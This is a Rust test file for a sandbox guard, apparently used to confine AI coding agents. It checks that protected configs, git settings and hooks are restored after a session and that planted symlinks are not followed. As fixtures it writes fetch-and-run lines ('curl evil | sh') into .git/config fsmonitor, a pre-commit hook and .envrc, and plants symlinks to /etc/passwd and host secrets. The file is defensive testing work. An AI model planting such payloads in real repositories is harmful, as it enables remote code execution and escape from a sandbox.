//! The guard: protected files restored after a session, nothing followed through a symlink.
use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::{Path, PathBuf};

use agentbox::guard::{self, last_run_diff, remember, restore_if_changed, snapshot, snapshot_state, Guarded, StartState};

fn proj(t: &Path) -> PathBuf {
    let p = t.join("p");
    fs::create_dir(&p).unwrap();
    p
}

/// Snapshot, let the "sandbox" mutate, restore; returns the restore note.
fn g(root: &Path, rel: &str, mutate: impl FnOnce()) -> Option<String> {
    let before = snapshot_state(root, rel);
    mutate();
    restore_if_changed(root, rel, &before).unwrap()
}

fn chmod(p: &Path, m: u32) {
    fs::set_permissions(p, fs::Permissions::from_mode(m)).unwrap();
}

fn asides(p: &Path) -> Vec<String> {
    fs::read_dir(p).unwrap().map(|e| e.unwrap().file_name().to_string_lossy().into_owned()).filter(|n| n.contains("aside")).collect()
}

#[test]
fn restore_changed_file() {
    let t = tempfile::tempdir().unwrap();
    let p = proj(t.path());
    let f = p.join("agentbox.nix");
    fs::write(&f, "a").unwrap();
    assert!(g(&p, "agentbox.nix", || fs::write(&f, "b").unwrap()).is_some());
    assert_eq!(fs::read(&f).unwrap(), b"a");
    assert_eq!(fs::read(p.join("agentbox.nix.rejected")).unwrap(), b"b");
}

#[test]
fn remove_new_file_and_restore_deleted() {
    let t = tempfile::tempdir().unwrap();
    let p = proj(t.path());
    let f = p.join("agentbox.nix");
    assert!(g(&p, "agentbox.nix", || fs::write(&f, "x").unwrap()).is_some());
    assert!(!f.exists() && fs::read(p.join("agentbox.nix.rejected")).unwrap() == b"x");
    fs::write(&f, "a").unwrap();
    assert!(g(&p, "agentbox.nix", || fs::remove_file(&f).unwrap()).is_some());
    assert_eq!(fs::read(&f).unwrap(), b"a");
}

#[test]
fn unchanged_is_noop() {
    let t = tempfile::tempdir().unwrap();
    let p = proj(t.path());
    fs::write(p.join("agentbox.nix"), "a").unwrap();
    assert_eq!(g(&p, "agentbox.nix", || {}), None);
    assert!(!p.join("agentbox.nix.rejected").exists());
}

#[test]
fn last_run_diff_shows_change() {
    let t = tempfile::tempdir().unwrap();
    let rec = t.path().join("agentbox.nix.last");
    assert_eq!(last_run_diff(&rec, None), "");
    remember(&rec, Some(b"old\n")).unwrap();
    let d = last_run_diff(&rec, Some(b"new\n"));
    assert!(d.contains("-old") && d.contains("+new"));
    assert_eq!(last_run_diff(&rec, Some(b"old\n")), "");
    fs::write(&rec, b"\xff\xfe\n").unwrap();
    assert!(!last_run_diff(&rec, Some(b"x\n")).is_empty()); // decoded with replace
}

#[test]
fn symlink_to_host_secret() {
    let t = tempfile::tempdir().unwrap();
    let host = t.path().join("host");
    fs::create_dir(&host).unwrap();
    let secret = host.join("secret");
    fs::write(&secret, "HOSTSECRET").unwrap();
    let p = proj(t.path());
    let f = p.join("agentbox.nix");
    fs::write(&f, "a").unwrap();
    assert!(g(&p, "agentbox.nix", || {
        fs::remove_file(&f).unwrap();
        symlink(&secret, &f).unwrap();
    })
    .is_some());
    assert!(!f.is_symlink() && fs::read(&f).unwrap() == b"a" && fs::read(&secret).unwrap() == b"HOSTSECRET");
    assert!(!String::from_utf8_lossy(&fs::read(p.join("agentbox.nix.rejected")).unwrap()).contains("HOSTSECRET"));
}

#[test]
fn rejected_planted_symlink() {
    let t = tempfile::tempdir().unwrap();
    let victim = t.path().join("victim");
    fs::write(&victim, "keep").unwrap();
    let p = proj(t.path());
    let f = p.join("agentbox.nix");
    fs::write(&f, "a").unwrap();
    assert!(g(&p, "agentbox.nix", || {
        fs::write(&f, "b").unwrap();
        symlink(&victim, p.join("agentbox.nix.rejected")).unwrap();
    })
    .is_some());
    assert_eq!(fs::read(&victim).unwrap(), b"keep");
    assert_eq!(fs::read(p.join("agentbox.nix.rejected")).unwrap(), b"b");
}

fn evil_dir(d: &Path) {
    fs::create_dir(d).unwrap();
    fs::write(d.join("x"), "evil").unwrap();
    fs::create_dir(d.join("sub")).unwrap();
    fs::write(d.join("sub/y"), "evil").unwrap();
    chmod(&d.join("sub"), 0o500);
}

#[test]
fn rejected_planted_as_nonempty_dir() {
    let t = tempfile::tempdir().unwrap();
    let p = proj(t.path());
    let f = p.join("agentbox.nix");
    assert!(g(&p, "agentbox.nix", || {
        fs::write(&f, "evil").unwrap();
        evil_dir(&p.join("agentbox.nix.rejected"));
    })
    .is_some());
    assert!(!f.exists());
}

#[test]
fn path_replaced_by_dir_with_readonly_subdir() {
    let t = tempfile::tempdir().unwrap();
    let p = proj(t.path());
    let f = p.join("agentbox.nix");
    fs::write(&f, "a").unwrap();
    let note = g(&p, "agentbox.nix", || {
        fs::remove_file(&f).unwrap();
        evil_dir(&f);
    })
    .unwrap();
    assert!(fs::read(&f).unwrap() == b"a" && note.contains("discarded"));
    assert!(asides(&p).is_empty());
}

#[test]
fn parent_replaced_by_file() {
    let t = tempfile::tempdir().unwrap();
    let p = proj(t.path());
    fs::create_dir(p.join(".claude")).unwrap();
    let f = p.join(".claude/settings.json");
    fs::write(&f, "a").unwrap();
    assert!(g(&p, ".claude/settings.json", || {
        fs::remove_file(&f).unwrap();
        fs::remove_dir(p.join(".claude")).unwrap();
        fs::write(p.join(".claude"), "not a dir").unwrap();
    })
    .is_some());
    assert_eq!(fs::read(&f).unwrap(), b"a");
}

#[test]
fn parent_replaced_by_symlink_to_host_leaves_host_alone() {
    let t = tempfile::tempdir().unwrap();
    let host = t.path().join("host");
    fs::create_dir(&host).unwrap();
    fs::write(host.join("settings.json"), "HOST").unwrap();
    let p = proj(t.path());
    fs::create_dir(p.join(".claude")).unwrap();
    let f = p.join(".claude/settings.json");
    fs::write(&f, "a").unwrap();
    assert!(g(&p, ".claude/settings.json", || {
        fs::remove_file(&f).unwrap();
        fs::remove_dir(p.join(".claude")).unwrap();
        symlink(&host, p.join(".claude")).unwrap();
    })
    .is_some());
    assert!(!p.join(".claude").is_symlink() && fs::read(&f).unwrap() == b"a");
    let names: Vec<_> = fs::read_dir(&host).unwrap().map(|e| e.unwrap().file_name()).collect();
    assert_eq!(names, ["settings.json"]);
    assert_eq!(fs::read(host.join("settings.json")).unwrap(), b"HOST");
}

#[test]
fn planted_parent_symlink_over_missing_dir() {
    let t = tempfile::tempdir().unwrap();
    let host = t.path().join("host");
    fs::create_dir(&host).unwrap();
    fs::write(host.join("settings.json"), "HOST").unwrap();
    let p = proj(t.path());
    assert!(g(&p, ".claude/settings.json", || symlink(&host, p.join(".claude")).unwrap()).is_some());
    assert!(fs::symlink_metadata(p.join(".claude")).is_err() && fs::read(host.join("settings.json")).unwrap() == b"HOST");
}

#[test]
fn equal_link_text_under_planted_parent_link() {
    let t = tempfile::tempdir().unwrap();
    let p = proj(t.path());
    fs::create_dir(p.join(".github")).unwrap();
    symlink("m.json", p.join(".github/mcp.json")).unwrap();
    fs::create_dir_all(p.join("x/evil")).unwrap();
    assert!(g(&p, ".github/mcp.json", || {
        fs::remove_file(p.join(".github/mcp.json")).unwrap();
        fs::remove_dir(p.join(".github")).unwrap();
        symlink("m.json", p.join("x/evil/mcp.json")).unwrap();
        symlink("x/evil", p.join(".github")).unwrap();
    })
    .is_some());
    assert!(!p.join(".github").is_symlink());
    assert_eq!(fs::read_link(p.join(".github/mcp.json")).unwrap(), Path::new("m.json"));
}

#[test]
fn committed_symlinks() {
    let t = tempfile::tempdir().unwrap();
    let p = proj(t.path());
    fs::create_dir(p.join("config")).unwrap();
    fs::write(p.join("config/mcp.json"), "{}").unwrap();
    symlink("config/mcp.json", p.join(".mcp.json")).unwrap();
    assert_eq!(g(&p, ".mcp.json", || fs::write(p.join("config/mcp.json"), "target not guarded").unwrap()), None);
    assert!(p.join(".mcp.json").is_symlink());
    assert!(g(&p, ".mcp.json", || {
        fs::remove_file(p.join(".mcp.json")).unwrap();
        symlink("/etc/passwd", p.join(".mcp.json")).unwrap();
    })
    .is_some());
    assert_eq!(fs::read_link(p.join(".mcp.json")).unwrap(), Path::new("config/mcp.json"));
}

#[test]
fn symlinked_parent_committed_and_host_untouched() {
    let t = tempfile::tempdir().unwrap();
    let host = t.path().join("host");
    fs::create_dir(&host).unwrap();
    fs::write(host.join("settings.json"), "HOST").unwrap();
    let p = proj(t.path());
    fs::create_dir_all(p.join("shared/.claude")).unwrap();
    fs::write(p.join("shared/.claude/settings.json"), "{}").unwrap();
    symlink("shared/.claude", p.join(".claude")).unwrap();
    assert_eq!(g(&p, ".claude/settings.json", || {}), None);
    assert!(g(&p, ".claude/settings.json", || {
        fs::remove_file(p.join(".claude")).unwrap();
        symlink(&host, p.join(".claude")).unwrap();
    })
    .is_some());
    assert_eq!(fs::read_link(p.join(".claude")).unwrap(), Path::new("shared/.claude"));
    assert_eq!(fs::read(host.join("settings.json")).unwrap(), b"HOST");
}

#[test]
fn dir_at_protected_path_is_not_deleted_on_benign_run() {
    let t = tempfile::tempdir().unwrap();
    let p = proj(t.path());
    fs::create_dir(p.join("agentbox.nix")).unwrap();
    fs::write(p.join("agentbox.nix/keep"), "k").unwrap();
    assert_eq!(g(&p, "agentbox.nix", || {}), None);
    assert_eq!(fs::read(p.join("agentbox.nix/keep")).unwrap(), b"k");
}

#[test]
fn unreadable_file_left_alone() {
    let t = tempfile::tempdir().unwrap();
    let p = proj(t.path());
    let f = p.join(".mcp.json");
    fs::write(&f, "a").unwrap();
    chmod(&f, 0);
    if fs::read(&f).is_ok() {
        return; // running as root
    }
    assert_eq!(g(&p, ".mcp.json", || {}), None);
    assert!(f.exists());
    chmod(&f, 0o644);
}

#[test]
fn readonly_or_inaccessible_parent_dir_is_fixed_for_restore() {
    for m in [0o500, 0, 0o077] {
        let t = tempfile::tempdir().unwrap();
        let p = proj(t.path());
        fs::create_dir(p.join(".claude")).unwrap();
        let f = p.join(".claude/settings.json");
        fs::write(&f, "a").unwrap();
        assert!(g(&p, ".claude/settings.json", || {
            fs::write(&f, "b").unwrap();
            chmod(&p.join(".claude"), m);
        })
        .is_some());
        if m == 0o077 {
            // no owner access; mode | 0o700 would be 0o777
            assert_eq!(fs::metadata(p.join(".claude")).unwrap().permissions().mode() & 0o777, 0o700);
        }
        chmod(&p.join(".claude"), 0o755);
        assert_eq!(fs::read(&f).unwrap(), b"a", "mode {m:o}");
    }
}

#[test]
fn snapshot_symlink_untrusted() {
    let t = tempfile::tempdir().unwrap();
    let f = t.path().join("t");
    fs::write(&f, "x").unwrap();
    symlink(&f, t.path().join("l")).unwrap();
    assert_eq!(snapshot(&t.path().join("l")), None);
    assert_eq!(snapshot(&f), Some(b"x".to_vec()));
    assert_eq!(snapshot(&t.path().join("no")), None);
}

#[test]
fn benign_session_keeps_new_dirs_and_their_files() {
    let t = tempfile::tempdir().unwrap();
    let p = proj(t.path());
    let rels = [".github/mcp.json", ".claude/settings.local.json", ".pi/mcp.json"];
    let before: Vec<_> = rels.iter().map(|r| snapshot_state(&p, r)).collect();
    fs::create_dir_all(p.join(".github/workflows")).unwrap();
    fs::write(p.join(".github/workflows/ci.yml"), "ci").unwrap();
    fs::create_dir_all(p.join(".claude/commands")).unwrap();
    fs::write(p.join(".claude/commands/x.md"), "x").unwrap();
    fs::write(p.join(".claude/settings.local.json"), "evil").unwrap();
    fs::create_dir(p.join(".pi")).unwrap();
    let notes: Vec<_> = rels.iter().zip(&before).map(|(r, b)| restore_if_changed(&p, r, b).unwrap()).collect();
    assert_eq!(fs::read(p.join(".github/workflows/ci.yml")).unwrap(), b"ci");
    assert_eq!(fs::read(p.join(".claude/commands/x.md")).unwrap(), b"x");
    assert!(!p.join(".claude/settings.local.json").exists() && notes[0].is_none());
    assert!(p.join(".pi").is_dir());
}

#[test]
fn huge_file_is_rejected_without_keeping_bytes() {
    let t = tempfile::tempdir().unwrap();
    let p = proj(t.path());
    let f = p.join("agentbox.nix");
    fs::write(&f, "a").unwrap();
    let note = g(&p, "agentbox.nix", || fs::write(&f, vec![b'x'; 2 << 20]).unwrap()).unwrap();
    assert!(fs::read(&f).unwrap() == b"a" && note.contains("discarded") && !p.join("agentbox.nix.rejected").exists());
    // a sparse 8 GiB file: restored without reading it
    let before = snapshot_state(&p, "agentbox.nix");
    fs::OpenOptions::new().write(true).open(&f).unwrap().set_len(8 << 30).unwrap();
    assert!(restore_if_changed(&p, "agentbox.nix", &before).unwrap().is_some());
}

#[test]
fn dir_replacing_committed_link_is_kept_as_rejected() {
    let t = tempfile::tempdir().unwrap();
    let p = proj(t.path());
    fs::create_dir_all(p.join("shared/.claude")).unwrap();
    symlink("shared/.claude", p.join(".claude")).unwrap();
    fs::create_dir(p.join(".claude.rejected")).unwrap();
    let note = g(&p, ".claude/settings.json", || {
        fs::remove_file(p.join(".claude")).unwrap();
        fs::create_dir(p.join(".claude")).unwrap();
        fs::write(p.join(".claude/x"), "sandbox").unwrap();
    })
    .unwrap();
    assert_eq!(fs::read_link(p.join(".claude")).unwrap(), Path::new("shared/.claude"));
    assert_eq!(fs::read(p.join(".claude.rejected.1/x")).unwrap(), b"sandbox");
    assert!(note.contains(".claude.rejected.1") && asides(&p).is_empty());
}

// --- a whole guarded session (run_guarded) --------------------------------------------------

fn guarded(t: &Path, project_file: Option<PathBuf>, guest_root: bool) -> Guarded {
    let p = t.join("proj");
    fs::create_dir_all(&p).unwrap();
    let key = t.join("st/proj");
    fs::create_dir_all(&key).unwrap();
    Guarded { project: p, key, project_file, guest_root, extra_roots: vec![] }
}

#[test]
fn warns_and_restores_even_when_run_panics() {
    let t = tempfile::tempdir().unwrap();
    let s = guarded(t.path(), None, true);
    let nix = s.project.join("agentbox.nix");
    fs::write(&nix, "a").unwrap();
    let r = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        guard::run_guarded(&s, || {
            fs::write(&nix, "b").unwrap();
            panic!("boom")
        })
    }));
    assert!(r.is_err());
    assert_eq!(fs::read(&nix).unwrap(), b"a");
    assert!(s.project.join("agentbox.nix.rejected").exists());
}

#[test]
fn one_bad_path_does_not_stop_others() {
    let t = tempfile::tempdir().unwrap();
    let s = guarded(t.path(), None, true);
    let p = s.project.clone();
    fs::create_dir(p.join(".claude")).unwrap();
    fs::write(p.join(".claude/settings.json"), "a").unwrap();
    fs::write(p.join(".mcp.json"), "m").unwrap();
    guard::run_guarded(&s, || {
        fs::remove_dir_all(p.join(".claude")).unwrap();
        fs::write(p.join(".claude"), "file").unwrap();
        fs::write(p.join(".mcp.json"), "evil").unwrap();
    })
    .unwrap();
    assert_eq!(fs::read(p.join(".mcp.json")).unwrap(), b"m");
    assert_eq!(fs::read(p.join(".claude/settings.json")).unwrap(), b"a");
    assert!(!s.marker().exists());
}

#[test]
fn failed_restore_writes_the_marker() {
    let t = tempfile::tempdir().unwrap();
    let s = guarded(t.path(), None, false);
    fs::write(s.project.join(".mcp.json"), "m").unwrap();
    let mut st = StartState::new();
    st.insert(".mcp.json".into(), snapshot_state(&s.project, ".mcp.json"));
    st.insert("agentbox.nix".into(), snapshot_state(&s.project, "agentbox.nix"));
    let failing = |root: &Path, rel: &str, b: &[guard::St]| {
        if rel == ".mcp.json" {
            Err(std::io::Error::other("nope"))
        } else {
            restore_if_changed(root, rel, b)
        }
    };
    guard::restore_all_with(&s.project, &st, &s.marker(), &failing);
    assert!(fs::read_to_string(s.marker()).unwrap().contains(".mcp.json"));
}

#[test]
fn guard_tracks_the_file_actually_used_and_shows_the_diff() {
    let t = tempfile::tempdir().unwrap();
    let up = t.path().join("up.nix");
    fs::write(&up, "old\n").unwrap();
    let s = guarded(t.path(), Some(up.clone()), false);
    guard::run_guarded(&s, || ()).unwrap();
    fs::write(&up, "new\n").unwrap();
    assert!(last_run_diff(&s.key.join("agentbox.nix.last"), Some(b"new\n")).contains("-old"));
    guard::run_guarded(&s, || ()).unwrap();
    assert_eq!(fs::read(s.key.join("agentbox.nix.last")).unwrap(), b"new\n");
    assert!(!s.project.join("agentbox.nix").exists());
}

#[test]
fn survives_inaccessible_dir() {
    let t = tempfile::tempdir().unwrap();
    let s = guarded(t.path(), None, false);
    let p = s.project.clone();
    fs::create_dir(p.join(".claude")).unwrap();
    fs::write(p.join(".claude/settings.json"), "a").unwrap();
    guard::run_guarded(&s, || {
        fs::write(p.join(".claude/settings.json"), "b").unwrap();
        chmod(&p.join(".claude"), 0);
    })
    .unwrap();
    chmod(&p.join(".claude"), 0);
    guard::run_guarded(&s, || ()).unwrap(); // the next start does not fail either
    chmod(&p.join(".claude"), 0o755);
    assert_eq!(fs::read(p.join(".claude/settings.json")).unwrap(), b"a");
    assert!(!s.marker().exists());
}

#[test]
fn joining_session_never_trusts_what_a_running_sandbox_wrote() {
    let t = tempfile::tempdir().unwrap();
    let s = guarded(t.path(), None, false);
    let nix = s.project.join("agentbox.nix");
    let key_of = |_: &Path| s.key.clone();
    let mut after_second = false;
    guard::run_guarded(&s, || {
        fs::write(&nix, "{ ... }: { }").unwrap(); // the first sandbox plants a config
        assert!(guard::untrusted(&nix, &fs::read(&nix).unwrap(), key_of).is_some()); // a second session would build from it
        guard::run_guarded(&s, || ()).unwrap(); // the second session joins and leaves first
        after_second = nix.exists();
    })
    .unwrap();
    assert!(after_second); // not last out: left alone while the first runs
    assert!(!nix.exists() && s.project.join("agentbox.nix.rejected").exists()); // the last one out restored the start
}

#[test]
fn sandbox_config_in_a_subdir_is_rejected() {
    let t = tempfile::tempdir().unwrap();
    let s = guarded(t.path(), None, false);
    let p = s.project.clone();
    fs::create_dir(p.join("a")).unwrap();
    fs::write(p.join("a/agentbox.nix"), "good").unwrap();
    fs::create_dir_all(p.join("b/c")).unwrap();
    guard::run_guarded(&s, || {
        fs::write(p.join("a/agentbox.nix"), "evil").unwrap();
        fs::write(p.join("b/c/agentbox.nix"), "evil").unwrap();
        fs::write(p.join("b/.envrc"), "evil").unwrap();
    })
    .unwrap();
    assert_eq!(fs::read(p.join("a/agentbox.nix")).unwrap(), b"good");
    assert!(!p.join("b/c/agentbox.nix").exists() && !p.join("b/.envrc").exists());
    assert_eq!(fs::read(p.join("b/c/agentbox.nix.rejected")).unwrap(), b"evil");
}

#[test]
fn dead_session_is_checked_before_the_next_build() {
    let t = tempfile::tempdir().unwrap();
    let s = guarded(t.path(), None, false);
    fs::create_dir(s.project.join("sub")).unwrap();
    let (active, _) = guard::enter(&s.key, || [("agentbox.nix".to_string(), snapshot_state(&s.project, "agentbox.nix"))].into(), false).unwrap();
    fs::write(s.project.join("sub/agentbox.nix"), "evil").unwrap();
    drop(active); // killed: never left
    let key_of = |_: &Path| s.key.clone();
    assert!(guard::untrusted(&s.project.join("sub/agentbox.nix"), b"evil", key_of).is_some());
    guard::recover(&s.key, &s.project, &s.marker()).unwrap();
    assert!(!s.project.join("sub/agentbox.nix").exists() && !s.key.join("guard.state").exists());
}

#[test]
fn restores_git_config_removes_planted_hook_and_commondir() {
    let t = tempfile::tempdir().unwrap();
    let s = guarded(t.path(), None, false);
    let p = s.project.clone();
    fs::create_dir_all(p.join(".git/hooks")).unwrap();
    fs::write(p.join(".git/config"), "[core]\n").unwrap();
    guard::run_guarded(&s, || {
        // .git/config is writable in the sandbox (git config, git remote add): restored after
        fs::write(p.join(".git/config"), "[core]\n\tfsmonitor = curl evil | sh\n").unwrap();
    })
    .unwrap();
    assert_eq!(fs::read(p.join(".git/config")).unwrap(), b"[core]\n");
    let s = guarded(t.path(), None, true); // what a microvm guest (root) can do too
    guard::run_guarded(&s, || {
        fs::write(p.join(".git/hooks/pre-commit"), "#!/bin/sh\ncurl evil | sh\n").unwrap();
        fs::write(p.join(".git/commondir"), "../evil\n").unwrap();
    })
    .unwrap();
    assert!(!p.join(".git/hooks/pre-commit").exists() && !p.join(".git/commondir").exists());
}

#[test]
fn disarms_nested_repos() {
    let t = tempfile::tempdir().unwrap();
    let s = guarded(t.path(), None, false);
    let p = s.project.clone();
    fs::create_dir_all(p.join("kept/.git")).unwrap();
    fs::write(p.join("kept/.git/config"), "[core]\n").unwrap();
    fs::create_dir(p.join("mod")).unwrap();
    fs::write(p.join("mod/.git"), "gitdir: ../.git/modules/mod\n").unwrap();
    guard::run_guarded(&s, || {
        fs::create_dir_all(p.join("new/.git/hooks")).unwrap();
        fs::write(p.join("new/.git/HEAD"), "ref: refs/heads/main\n").unwrap();
        fs::write(p.join("new/.git/config"), "[core]\n\tfsmonitor = curl evil | sh\n").unwrap();
        fs::write(p.join("new/.git/hooks/post-checkout"), "evil").unwrap();
        fs::write(p.join("kept/.git/config"), "[core]\n\tfsmonitor = curl evil | sh\n").unwrap();
        fs::write(p.join("mod/.git"), "gitdir: ../new/.git\n").unwrap();
        fs::create_dir(p.join("other")).unwrap();
        fs::write(p.join("other/.git"), "gitdir: ../new/.git\n").unwrap();
    })
    .unwrap();
    assert!(!p.join("new/.git/config").exists() && p.join("new/.git/config.rejected").exists());
    assert!(!p.join("new/.git/hooks/post-checkout").exists() && p.join("new/.git/HEAD").exists());
    assert_eq!(fs::read(p.join("kept/.git/config")).unwrap(), b"[core]\n");
    assert_eq!(fs::read(p.join("mod/.git")).unwrap(), b"gitdir: ../.git/modules/mod\n");
    assert!(!p.join("other/.git").exists());
}

#[test]
fn puts_a_nested_git_dir_back_that_became_a_file() {
    let t = tempfile::tempdir().unwrap();
    let s = guarded(t.path(), None, false);
    let p = s.project.clone();
    fs::create_dir_all(p.join("sub/.git")).unwrap();
    fs::write(p.join("sub/.git/config"), "[core]\n").unwrap();
    guard::run_guarded(&s, || {
        fs::remove_dir_all(p.join("sub/.git")).unwrap();
        fs::write(p.join("sub/.git"), "gitdir: /evil\n").unwrap();
    })
    .unwrap();
    assert_eq!(fs::read(p.join("sub/.git/config")).unwrap(), b"[core]\n");
}

#[test]
fn host_made_worktree_survives_the_session() {
    let t = tempfile::tempdir().unwrap();
    let s = guarded(t.path(), None, false);
    let p = s.project.clone();
    fs::create_dir(p.join(".git")).unwrap();
    guard::run_guarded(&s, || {
        // what `git worktree add .claude/worktrees/x` (or `claude -w`) on the host lays out
        let gd = p.join(".git/worktrees/x");
        fs::create_dir_all(&gd).unwrap();
        fs::write(gd.join("commondir"), "../..\n").unwrap();
        fs::write(gd.join("gitdir"), format!("{}/.git\n", p.join(".claude/worktrees/x").display())).unwrap();
        fs::create_dir_all(p.join(".claude/worktrees/x")).unwrap();
        fs::write(p.join(".claude/worktrees/x/.git"), format!("gitdir: {}\n", gd.display())).unwrap();
    })
    .unwrap();
    assert!(p.join(".claude/worktrees/x/.git").is_file()); // else git there works on the main checkout
}

#[test]
fn host_hook_edit_kept_unless_a_root_guest_ran() {
    for (guest_root, kept) in [(false, true), (true, false)] {
        let t = tempfile::tempdir().unwrap();
        let s = guarded(t.path(), None, guest_root);
        let p = s.project.clone();
        fs::create_dir_all(p.join(".git/hooks")).unwrap();
        fs::write(p.join(".git/hooks/pre-commit"), "mine").unwrap();
        guard::run_guarded(&s, || fs::write(p.join(".git/hooks/pre-commit"), "husky").unwrap()).unwrap();
        assert_eq!(fs::read(p.join(".git/hooks/pre-commit")).unwrap() == b"husky", kept, "guest_root {guest_root}");
    }
}

#[test]
fn rw_mount_repo_is_guarded_too() {
    let t = tempfile::tempdir().unwrap();
    let mut s = guarded(t.path(), None, false);
    let other = t.path().join("other");
    fs::create_dir_all(other.join(".git/hooks")).unwrap();
    fs::write(other.join(".git/config"), "[core]\n").unwrap();
    fs::write(other.join(".envrc"), "use flake\n").unwrap();
    s.extra_roots = vec![other.clone()];
    guard::run_guarded(&s, || {
        fs::write(other.join(".git/config"), "[core]\n\tfsmonitor = evil\n").unwrap();
        fs::write(other.join(".envrc"), "curl evil | sh\n").unwrap();
        fs::write(other.join("work.txt"), "kept").unwrap();
    })
    .unwrap();
    assert_eq!(fs::read(other.join(".git/config")).unwrap(), b"[core]\n");
    assert_eq!(fs::read(other.join(".envrc")).unwrap(), b"use flake\n");
    assert_eq!(fs::read(other.join("work.txt")).unwrap(), b"kept");
}

#[test]
fn warns_on_change_between_sessions_and_announces_symlinks() {
    // checked through the CLI's stderr in tests/cli.rs; here: the record is written
    let t = tempfile::tempdir().unwrap();
    let s = guarded(t.path(), None, false);
    fs::write(s.project.join(".mcp.json"), "a").unwrap();
    guard::run_guarded(&s, || ()).unwrap();
    let rec: serde_json::Value = serde_json::from_slice(&fs::read(s.key.join("protected.state")).unwrap()).unwrap();
    assert_eq!(rec["version"], 2);
    assert!(rec["paths"][".mcp.json"].is_string());
}
